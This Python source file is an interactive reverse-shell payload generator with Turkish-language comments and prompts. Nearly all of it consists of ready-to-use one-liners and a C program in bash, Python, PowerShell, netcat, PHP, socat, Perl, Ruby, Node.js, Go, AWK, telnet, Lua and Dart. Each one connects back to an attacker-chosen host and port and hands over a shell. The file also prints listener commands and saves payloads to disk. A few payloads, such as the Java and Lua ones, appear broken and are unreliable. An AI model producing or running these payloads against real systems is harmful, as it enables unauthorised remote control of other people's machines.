#!/usr/bin/env python3
"""
Reverse Shell Generator - RSG
Gelişmiş reverse shell payload generator
"""

import sys
import os
import argparse
from datetime import datetime

def print_banner():
    banner = r'''
  _______          ___   _  _____ _    _ ______ _      _      
 |  __ \ \        / / \ | |/ ____| |  | |  ____| |    | |     
 | |__) \ \  /\  / /|  \| | (___ | |__| | |__  | |    | |     
 |  ___/ \ \/  \/ / | . ` |\___ \|  __  |  __| | |    | |     
 | |      \  /\  /  | |\  |____) | |  | | |____| |____| |____ 
 |_|       \/  \/   |_| \_|_____/|_|  |_|______|______|______|

                Made by lokidres
'''
    print(banner)

class ReverseShellGenerator:
    def __init__(self, lhost, lport):
        self.lhost = lhost
        self.lport = lport
        self.payloads = {}
        self.setup_payloads()
    
    def setup_payloads(self):
        """Tüm reverse shell payload'larını hazırla"""
        
        # Bash payload'ları
        self.payloads['bash'] = {
            'name': 'Bash TCP',
            'payload': f"bash -i >& /dev/tcp/{self.lhost}/{self.lport} 0>&1",
            'description': 'Basit ve etkili bash reverse shell'
        }
        
        self.payloads['bash_udp'] = {
            'name': 'Bash UDP',
            'payload': f"bash -i >& /dev/udp/{self.lhost}/{self.lport} 0>&1",
            'description': 'UDP üzerinden bash reverse shell'
        }
        
        # Python payload'ları
        self.payloads['python'] = {
            'name': 'Python Standard',
            'payload': f'''python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{self.lhost}",{self.lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")' ''',
            'description': 'Python ile interactive shell'
        }
        
        self.payloads['python3'] = {
            'name': 'Python3 One-liner',
            'payload': f'''python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("{self.lhost}",{self.lport}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")' ''',
            'description': 'Python3 kısa versiyon'
        }
        
        # PowerShell payload'ları
        self.payloads['powershell'] = {
            'name': 'PowerShell TCP',
            'payload': f'''powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{self.lhost}',{self.lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"''',
            'description': 'PowerShell full featured reverse shell'
        }
        
        # Netcat payload'ları
        self.payloads['nc_traditional'] = {
            'name': 'Netcat Traditional',
            'payload': f"nc -e /bin/sh {self.lhost} {self.lport}",
            'description': 'Klasik netcat reverse shell'
        }
        
        self.payloads['nc_openbsd'] = {
            'name': 'Netcat OpenBSD',
            'payload': f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {self.lhost} {self.lport} >/tmp/f",
            'description': 'OpenBSD netcat ile named pipe kullanımı'
        }
        
        # PHP payload'ları
        self.payloads['php'] = {
            'name': 'PHP System',
            'payload': f'''php -r '$sock=fsockopen("{self.lhost}",{self.lport});exec("/bin/sh -i <&3 >&3 2>&3");' ''',
            'description': 'PHP command line reverse shell'
        }
        
        self.payloads['php_advanced'] = {
            'name': 'PHP Advanced',
            'payload': f'''php -r '$s=fsockopen("{self.lhost}",{self.lport});$p=proc_open("/bin/sh", array(0=>$s,1=>$s,2=>$s),$i);' ''',
            'description': 'PHP proc_open ile gelişmiş shell'
        }
        
        # Socat payload'ları
        self.payloads['socat'] = {
            'name': 'Socat TCP',
            'payload': f"socat TCP:{self.lhost}:{self.lport} EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane",
            'description': 'Socat ile stabil shell bağlantısı'
        }
        
        # Perl payload'ları
        self.payloads['perl'] = {
            'name': 'Perl Socket',
            'payload': f'''perl -e 'use Socket;$i="{self.lhost}";$p={self.lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}' ''',
            'description': 'Perl socket programming ile reverse shell'
        }
        
        # Ruby payload'ları
        self.payloads['ruby'] = {
            'name': 'Ruby TCP',
            'payload': f'''ruby -rsocket -e 'c=TCPSocket.new("{self.lhost}",{self.lport});while(cmd=c.gets);IO.popen(cmd,"r"){{|io|c.print io.read}}end' ''',
            'description': 'Ruby TCP socket ile command execution'
        }
        
        # Node.js payload'ları
        self.payloads['nodejs'] = {
            'name': 'Node.js Child Process',
            'payload': f'''node -e "require('child_process').exec('nc -e /bin/sh {self.lhost} {self.lport}')" ''',
            'description': 'Node.js child process ile netcat tetikleme'
        }
        
        # Java payload'ları
        self.payloads['java'] = {
            'name': 'Java Runtime',
            'payload': f'''java -cp . Exploit // Runtime.getRuntime().exec("bash -c {{echo,{self.lhost}}}|{{base64,-d}}|{{bash,-i}}")''',
            'description': 'Java runtime exec ile shell'
        }
        
        # Golang payload'ları
        self.payloads['golang'] = {
            'name': 'Go Lang TCP',
            'payload': f'''echo 'package main;import"os/exec";import"net";func main(){{c,_:=net.Dial("tcp","{self.lhost}:{self.lport}");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}' > /tmp/shell.go && go run /tmp/shell.go''',
            'description': 'Go programlama dili ile reverse shell'
        }
        
        # Awk payload'ları
        self.payloads['awk'] = {
            'name': 'AWK TCP',
            'payload': f'''awk 'BEGIN {{s = "/inet/tcp/0/{self.lhost}/{self.lport}"; while(1) {{ printf "> " |& s; s |& getline c; if(c) {{ while ((c |& getline) > 0) print $0 |& s; close(c); }} }} }}' /dev/null''',
            'description': 'AWK ile network programming'
        }
        
        # Telnet payload'ları
        self.payloads['telnet'] = {
            'name': 'Telnet Pipe',
            'payload': f"TF=$(mktemp -u); mkfifo $TF && telnet {self.lhost} {self.lport} 0<$TF | /bin/sh 1>$TF",
            'description': 'Telnet ile named pipe kullanımı'
        }
        
        # Lua payload'ları
        self.payloads['lua'] = {
            'name': 'Lua Socket',
            'payload': f'''lua -e "require('socket');require('os');t=socket.tcp();t:connect('{self.lhost}','{self.lport}');os.execute('/bin/sh -i <&3 >&3 2>&3');" ''',
            'description': 'Lua socket kütüphanesi ile bağlantı'
        }
        
        # Dart payload'ları
        self.payloads['dart'] = {
            'name': 'Dart IO',
            'payload': f'''dart -e 'import "dart:io";Socket.connect("{self.lhost}", {self.lport}).then((socket) {{ Process.start("sh", []).then((process) {{ process.stdin.pipe(socket); socket.pipe(process.stdout); socket.pipe(process.stderr); }}); }});' ''',
            'description': 'Dart programlama dili ile shell'
        }
        
        # C payload'ları
        self.payloads['c_source'] = {
            'name': 'C Source Code',
            'payload': f'''// C Reverse Shell - Derle: gcc shell.c -o shell
#include <stdio.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <unistd.h>

int main() {{
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr = {{0}};
    addr.sin_family = AF_INET;
    addr.sin_port = htons({self.lport});
    inet_pton(AF_INET, "{self.lhost}", &addr.sin_addr);
    connect(sock, (struct sockaddr*)&addr, sizeof(addr));
    
    dup2(sock, 0);
    dup2(sock, 1);
    dup2(sock, 2);
    
    execl("/bin/sh", "sh", NULL);
    return 0;
}}''',
            'description': 'C source code - derlenmesi gerekiyor'
        }

    def list_categories(self):
        """Mevcut payload'ları listele"""
        print("\n" + "="*60)
        print("📋 MEVCUT REVERSE SHELL PAYLOADLARI")
        print("="*60)
        
        for i, (key, payload) in enumerate(self.payloads.items(), 1):
            print(f"{i:2d}. {payload['name']}")
        
        print("\n" + "="*60)

    def get_payload(self, choice):
        """Seçime göre payload döndür"""
        if choice.isdigit():
            index = int(choice)
            all_payloads = list(self.payloads.keys())
            if 1 <= index <= len(all_payloads):
                return self.payloads[all_payloads[index-1]]
        return None

    def generate_payload(self, choice):
        """Payload oluştur ve detaylı bilgi göster"""
        payload_data = self.get_payload(choice)
        
        if not payload_data:
            print(f"❌ Geçersiz seçim: {choice}")
            return None
        
        print(f"\n🎯 Seçilen: {payload_data['name']}")
        print(f"📝 Açıklama: {payload_data['description']}")
        print("\n" + "="*50)
        print("💻 PAYLOAD:")
        print("="*50)
        print(payload_data['payload'])
        print("="*50)
        
        return payload_data

def get_listener_commands(lport):
    """Listener komutlarını göster"""
    commands = {
        'Netcat': f"nc -lvnp {lport}",
        'Ncat': f"ncat -lvnp {lport}",
        'Socat': f"socat file:`tty`,raw,echo=0 TCP-L:{lport}",
        'PowerShell': f"powershell -c \"$listener = [System.Net.Sockets.TcpListener]{lport}; $listener.Start(); while($true){{ $client = $listener.AcceptTcpClient() }}\"",
        'Rustcat': f"rustcat -l -p {lport}",
        'Pwncat': f"pwncat -l {lport}"
    }
    
    print("\n🔊 LİSTENER KOMUTLARI:")
    print("="*40)
    for name, cmd in commands.items():
        print(f"{name:12} : {cmd}")

def save_payload(payload_data, filename=None):
    """Payload'ı dosyaya kaydet"""
    if not filename:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"payload_{timestamp}.txt"
    
    try:
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(f"# Reverse Shell Payload - {payload_data['name']}\n")
            f.write(f"# Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"# Description: {payload_data['description']}\n")
            f.write(f"# LHOST: {payload_data['payload'].split('/')[2].split(':')[0] if '/' in payload_data['payload'] else 'N/A'}\n")
            f.write(f"# LPORT: {payload_data['payload'].split('/')[2].split(':')[1].split()[0] if '/' in payload_data['payload'] and ':' in payload_data['payload'] else 'N/A'}\n")
            f.write("\n" + payload_data['payload'] + "\n")
        
        print(f"✅ Payload kaydedildi: {filename}")
        return True
    except Exception as e:
        print(f"❌ Kaydetme hatası: {e}")
        return False

def main():
    parser = argparse.ArgumentParser(description='Reverse Shell Generator - RSG Tool')
    parser.add_argument('-l', '--lhost', help='Local IP address (dinleyici IP)')
    parser.add_argument('-p', '--lport', help='Local port (dinleyici port)')
    parser.add_argument('-o', '--output', help='Output file for payload')
    
    args = parser.parse_args()
    
    # Banner göster
    print_banner()
    
    # LHOST ve LPORT al
    lhost = args.lhost
    lport = args.lport
    
    if not lhost:
        lhost = input("🔍 LHOST (dinleyici IP adresi): ").strip()
    
    if not lport:
        lport = input("🔍 LPORT (dinleyici port): ").strip()
    
    # Generator oluştur
    generator = ReverseShellGenerator(lhost, lport)
    
    while True:
        # Kategori listesini göster
        generator.list_categories()
        
        # Kullanıcı seçimi
        print("\n💡  Sayı (1-20) veya payload adı yazabilirsiniz")
        print("💡 Çıkmak için 'q' veya 'exit' yazın")
        choice = input("\n🎯 Seçiminiz: ").strip()
        
        if choice.lower() in ['q', 'quit', 'exit']:
            print("👋 Çıkış yapılıyor...")
            break
        
        # Payload oluştur
        payload_data = generator.generate_payload(choice)
        
        if payload_data:
            # Listener komutlarını göster
            get_listener_commands(lport)
            
            # Kaydetme seçeneği
            save_choice = input("\n💾 Payload'ı dosyaya kaydetmek ister misiniz? (y/N): ").strip().lower()
            if save_choice == 'y':
                filename = input("📁 Dosya adı (boş bırakılırsa otomatik oluşturulur): ").strip()
                save_payload(payload_data, filename if filename else None)
            
            # Devam etmek isteyip istemediğini sor
            continue_choice = input("\n🔄 Başka payload oluşturmak ister misiniz? (Y/n): ").strip().lower()
            if continue_choice == 'n':
                print("👋 Çıkış yapılıyor...")
                break
        
        print("\n" + "="*60 + "\n")

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n❌ Kullanıcı tarafından durduruldu")
        sys.exit(1)
    except Exception as e:
        print(f"\n\n💥 Beklenmeyen hata: {e}")
        sys.exit(1)